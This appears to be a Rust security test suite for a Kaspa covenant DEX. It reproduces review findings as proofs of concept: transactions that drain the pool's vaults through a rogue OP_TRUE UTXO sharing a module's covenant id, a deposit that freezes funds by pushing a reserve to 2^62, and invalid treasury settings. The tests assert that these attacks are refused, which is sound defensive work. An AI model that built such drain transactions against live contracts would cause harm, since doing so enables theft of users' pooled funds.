// ============================================================
// Findings of the independent review (agent that only saw the code),
// reproduced as executable proofs of concept.
//
// Tests named `*_must_be_refused` assert the SECURE behaviour: they fail
// while the vulnerability exists and pass once it is fixed.
// Tests named `*_characterization` document a trust assumption that no
// contract can enforce (deployer-controlled genesis).
// ============================================================

#[path = "dex.rs"]
mod dex;
use dex::*;

use kaspa_consensus_core::Hash;
use kaspa_consensus_core::tx::TransactionOutput;

/// A "rogue" covenant UTXO: P2SH of the script `OP_TRUE`, spendable by
/// anyone, carrying an arbitrary covenant id.
const OP_TRUE: [u8; 1] = [0x51];

fn rogue_input(cov: Hash) -> In {
    In::Cov { bytecode: OP_TRUE.to_vec(), cov, value: DUST, sigscript: push_redeem(&OP_TRUE) }
}

/// Covenant id of a genesis GROUP of several outputs authorized by one input.
fn group_id(auth_input: usize, outs: &[(u32, &[u8])]) -> Hash {
    let outputs: Vec<(u32, TransactionOutput)> =
        outs.iter().map(|(i, bc)| (*i, TransactionOutput { value: DUST, script_public_key: p2sh(bc), covenant: None })).collect();
    kaspa_consensus_core::hashing::covenant_id::covenant_id(outpoint(auth_input), outputs.iter().map(|(i, o)| (*i, o)))
}

// ══════════════════════════════════════════════════════════════
// CRITICAL — a rogue output in a module's genesis group
// ══════════════════════════════════════════════════════════════

fn pm_state(remaining: i64, mint_amount: i64) -> Vec<(&'static str, V)> {
    let d = dex();
    vec![
        ("gen__kcc20_template", V::Bytes(d.kcc20.hash.to_vec())),
        ("gen__public_mint_template", V::Bytes(d.pm.hash.to_vec())),
        ("remaining", V::Int(remaining)),
        ("mint_amount", V::Int(mint_amount)),
        ("owner", V::Bytes(vec![0x11; 32])),
        ("extension_commitment", V::Bytes(EXT.to_vec())),
    ]
}

/// DexAmm.init (anyone can submit it). `rogue = true` adds an OP_TRUE
/// output to the DexSwap genesis group (same covenant id as DexSwap).
/// Returns the tx and the recorded swap id.
fn amm_init(committed: Config, rogue: bool) -> (Built, Hash) {
    let d = dex();
    let sw_bc = module_bytecode(&d.swap, AMM_ID);
    let dep_bc = module_bytecode(&d.deposit, AMM_ID);
    let wd_bc = module_bytecode(&d.withdraw, AMM_ID);
    // Outputs: 0 AMM', 1 DexSwap, 2 DexDeposit, 3 DexWithdraw, 4 PM', 5 LP vault, [6 ROGUE]
    let sw_id = if rogue { group_id(2, &[(1, &sw_bc), (6, &OP_TRUE)]) } else { genesis_id(2, 1, DUST, &sw_bc) };
    let dep_id = genesis_id(3, 2, DUST, &dep_bc);
    let wd_id = genesis_id(4, 3, DUST, &wd_bc);
    let prev = Pool { cfg: committed, ..Pool::fresh() };
    let next = Pool { cfg: Config { swap_id: sw_id, deposit_id: dep_id, withdraw_id: wd_id, ..committed }, ..prev };
    let amm_bc = prev.amm_bytecode();
    let lp_vault = Kcc20::vault(LP_TOTAL);
    let args = vec![
        V::Array(vec![next.amm_value()]),
        committed.value(),
        V::Int(1),
        V::Int(2),
        V::Int(3),
        V::Int(1),
        V::Bytes(d.swap.hash.to_vec()),
        V::Bytes(d.deposit.hash.to_vec()),
        V::Bytes(d.withdraw.hash.to_vec()),
        V::Bytes(d.swap.pre.clone()),
        V::Bytes(d.swap.suf.clone()),
        V::Bytes(d.deposit.pre.clone()),
        V::Bytes(d.deposit.suf.clone()),
        V::Bytes(d.withdraw.pre.clone()),
        V::Bytes(d.withdraw.suf.clone()),
        V::Bytes(d.kcc20.pre.clone()),
        V::Bytes(d.kcc20.suf.clone()),
    ];
    let pm_bc = d.pm.instance(pm_state(LP_TOTAL, LP_TOTAL));
    let mint_args = vec![lp_vault.next_state(), V::Bytes(d.kcc20.pre.clone()), V::Bytes(d.kcc20.suf.clone())];
    let mut outputs = vec![
        Out::Cov { bytecode: next.amm_bytecode(), cov: AMM_ID, auth: 0, value: DUST },
        Out::Cov { bytecode: sw_bc, cov: sw_id, auth: 2, value: DUST },
        Out::Cov { bytecode: dep_bc, cov: dep_id, auth: 3, value: DUST },
        Out::Cov { bytecode: wd_bc, cov: wd_id, auth: 4, value: DUST },
        Out::Cov { bytecode: d.pm.instance(pm_state(0, LP_TOTAL)), cov: LP_ID, auth: 1, value: DUST },
        Out::Cov { bytecode: lp_vault.bytecode(), cov: LP_ID, auth: 1, value: DUST },
    ];
    if rogue {
        outputs.push(Out::Cov { bytecode: OP_TRUE.to_vec(), cov: sw_id, auth: 2, value: DUST });
    }
    let b = build(
        vec![
            In::Cov { bytecode: amm_bc.clone(), cov: AMM_ID, value: DUST, sigscript: d.amm.decl_sigscript("init", args, &amm_bc) },
            In::Cov { bytecode: pm_bc.clone(), cov: LP_ID, value: DUST, sigscript: d.pm.entry_sigscript("mint", mint_args, &pm_bc) },
            In::Wallet { value: 1_000_000 },
            In::Wallet { value: 1_000_000 },
            In::Wallet { value: 1_000_000 },
        ],
        outputs,
    );
    (b, sw_id)
}

#[test]
fn ir1a_init_accepts_a_rogue_output_in_a_module_genesis_group_characterization() {
    // Step 1 of the critical attack: anyone can submit init (no signature),
    // and init only validates the designated module output, not the other
    // outputs sharing its covenant id.
    let (b, _) = amm_init(Config::unlinked(), true);
    assert_ok(&b, "IR1A");
    println!("✓ IR1A: init accepted with a rogue OP_TRUE output sharing DexSwap's covenant id");
}

/// Step 2: the rogue UTXO is presented as "the" swap module; no module
/// logic runs, and the three vaults are emptied to the attacker.
fn drain_with_rogue_module(rogue_id: Hash) -> Built {
    let d = dex();
    let thief = wallet();
    let mut p = seeded_pool();
    p.cfg.swap_id = rogue_id;
    let next = p.with(0, 0, 0, p.lp_supply);
    let amm_bc = p.amm_bytecode();
    build(
        vec![
            In::Cov {
                bytecode: amm_bc.clone(),
                cov: AMM_ID,
                value: DUST,
                sigscript: delegate_sigscript(&amm_bc, &next, &p.cfg, 1, &d.swap),
            },
            rogue_input(rogue_id),
            In::Vault { state: Kcc20::vault(p.reserve_a), token: TOKEN_A },
            In::Vault { state: Kcc20::vault(p.reserve_b), token: TOKEN_B },
            In::Vault { state: Kcc20::vault(p.lp_vault), token: LP_ID },
            In::Wallet { value: 1_000_000 },
        ],
        vec![
            Out::Cov { bytecode: next.amm_bytecode(), cov: AMM_ID, auth: 0, value: DUST },
            Out::Token { state: Kcc20::p2pk(&thief.pk, p.reserve_a), token: TOKEN_A },
            Out::Token { state: Kcc20::p2pk(&thief.pk, p.reserve_b), token: TOKEN_B },
            Out::Token { state: Kcc20::p2pk(&thief.pk, p.lp_vault), token: LP_ID },
        ],
    )
}

#[test]
fn ir1b_critical_rogue_module_drain_must_be_refused() {
    let (_, sw_id) = amm_init(Config::unlinked(), true);
    let b = drain_with_rogue_module(sw_id);
    let failing = failing_inputs(&b);
    assert!(
        !failing.is_empty(),
        "CRITICAL CONFIRMED: the pool's three vaults were emptied using a rogue UTXO that shares DexSwap's covenant id"
    );
    println!("✓ IR1B: drain through a rogue module UTXO refused by inputs {failing:?}");
}

// ══════════════════════════════════════════════════════════════
// HIGH (deployer trust) — rogue output in the AMM's own genesis group
// ══════════════════════════════════════════════════════════════

#[test]
fn ir2a_rogue_amm_id_utxo_drains_vaults_characterization() {
    // If the AMM's genesis group contains an extra UTXO with the AMM's
    // covenant id (only the deployer can create it), KCC20 releases the
    // vaults to anyone spending that UTXO — the AMM never runs. No DEX
    // contract can see a genesis: users must verify the AMM genesis
    // transaction (single output) off-chain.
    let thief = wallet();
    let p = seeded_pool();
    let b = build(
        vec![
            rogue_input(AMM_ID),
            In::Vault { state: Kcc20::vault(p.reserve_a), token: TOKEN_A },
            In::Wallet { value: 1_000_000 },
        ],
        vec![Out::Token { state: Kcc20::p2pk(&thief.pk, p.reserve_a), token: TOKEN_A }],
    );
    assert_ok(&b, "IR2A");
    println!("✓ IR2A (deployer trust): a rogue UTXO carrying the AMM covenant id releases vault A without the AMM");
}

// ══════════════════════════════════════════════════════════════
// MEDIUM — reserves pushed to 2^62 freeze the pool
// ══════════════════════════════════════════════════════════════

const TWO62: i64 = 1 << 62;

#[test]
fn ir3_deposit_pushing_a_reserve_to_2_62_must_be_refused() {
    // A huge deposit makes reserve_a ≥ 2^62. Every later swap, deposit and
    // withdrawal then fails in mul128 (requires < 2^62): LP funds frozen.
    let p = seeded_pool();
    let da = TWO62 - p.reserve_a + 5;
    let db = ((da as i128 * p.reserve_b as i128) / p.reserve_a as i128) as i64 + 1;
    let dl = max_mint(p, da, db);
    let b = deposit_tx(p, da, db, dl, p.lp_supply + dl, LiqOpts::default());
    assert!(b.run(IN_MODULE).is_err(), "MEDIUM CONFIRMED: deposit pushing reserve_a to {} (≥ 2^62) accepted", p.reserve_a + da);
    println!("✓ IR3: deposit pushing a reserve to ≥ 2^62 refused by DexDeposit");
}

#[test]
fn ir3b_frozen_pool_after_a_2_62_reserve_characterization() {
    // Consequence if IR3 were accepted: with reserve_a ≥ 2^62, a fair
    // withdrawal can no longer be validated.
    let mut p = seeded_pool();
    p.reserve_a = TWO62 + 5;
    let (da, db) = max_redeem(p, 1_000_000);
    let b = withdraw_tx(p, 1_000_000, da, db, LiqOpts::default());
    assert!(b.run(IN_MODULE).is_err());
    println!("✓ IR3B: with reserve_a ≥ 2^62 an honest withdrawal fails (frozen funds) — hence IR3 must be refused");
}

// ══════════════════════════════════════════════════════════════
// INFO — invalid treasury configuration accepted at init
// ══════════════════════════════════════════════════════════════

#[test]
fn ir6_init_with_invalid_treasury_scheme_must_be_refused() {
    // treasury_scheme 0x05 is not a KCC20 owner scheme: every swap would
    // fail (KCC20 rejects the treasury output), freezing trading forever.
    let c = Config { treasury_scheme: 0x05, ..Config::unlinked() };
    let (b, _) = amm_init(c, false);
    assert!(b.run(IN_AMM).is_err(), "INFO CONFIRMED: init accepted treasury_scheme 0x05 (no swap could ever pay the treasury)");
    println!("✓ IR6: init with treasury_scheme 0x05 refused by DexAmm");
}

#[test]
fn ir0_honest_init_control() {
    let (b, _) = amm_init(Config::unlinked(), false);
    assert_ok(&b, "IR0");
    println!("✓ IR0: honest init accepted (control for IR1A / IR6)");
}

#[test]
fn ir1c_genuine_module_code_under_the_wrong_module_id_must_be_refused() {
    // Variant of IR1: the rogue output of the DexSwap genesis group runs the
    // GENUINE DexDeposit code (bound to this AMM). It is presented as the
    // swap module: the AMM must check that a swap-id input runs the swap
    // template.
    let mut p = seeded_pool();
    let rogue_swap_id = Hash::from_bytes([0x5A; 32]);
    p.cfg.swap_id = rogue_swap_id;
    let (da, db) = (1_000_000, 100_000);
    let dl = max_mint(p, da, db);
    let b = deposit_tx(p, da, db, dl, p.lp_supply + dl, LiqOpts { module_cov: Some(rogue_swap_id), ..Default::default() });
    let failing = failing_inputs(&b);
    // Already refused by DexDeposit itself (it checks its own covenant id);
    // with the IR1 fix DexAmm refuses it too (defence in depth).
    assert!(!failing.is_empty(), "genuine DexDeposit code under the swap module id accepted");
    if amm_checks_module_template() {
        assert!(failing.contains(&IN_AMM), "fixed DexAmm must refuse it too");
    }
    println!("✓ IR1C: genuine DexDeposit code under the swap module id refused (failing inputs {failing:?})");
}

#[test]
fn ir6b_init_with_the_amm_as_treasury_must_be_refused() {
    // A treasury owned by the pool's own covenant would mix fees with the
    // pool's vaults.
    let c = Config { treasury_owner: AMM_ID.as_bytes(), treasury_scheme: OWNER_COVENANT_ID, ..Config::unlinked() };
    let (b, _) = amm_init(c, false);
    assert!(b.run(IN_AMM).is_err(), "init accepted the AMM itself as treasury owner");
    println!("✓ IR6B: init with the AMM's own covenant id as treasury refused by DexAmm");
}
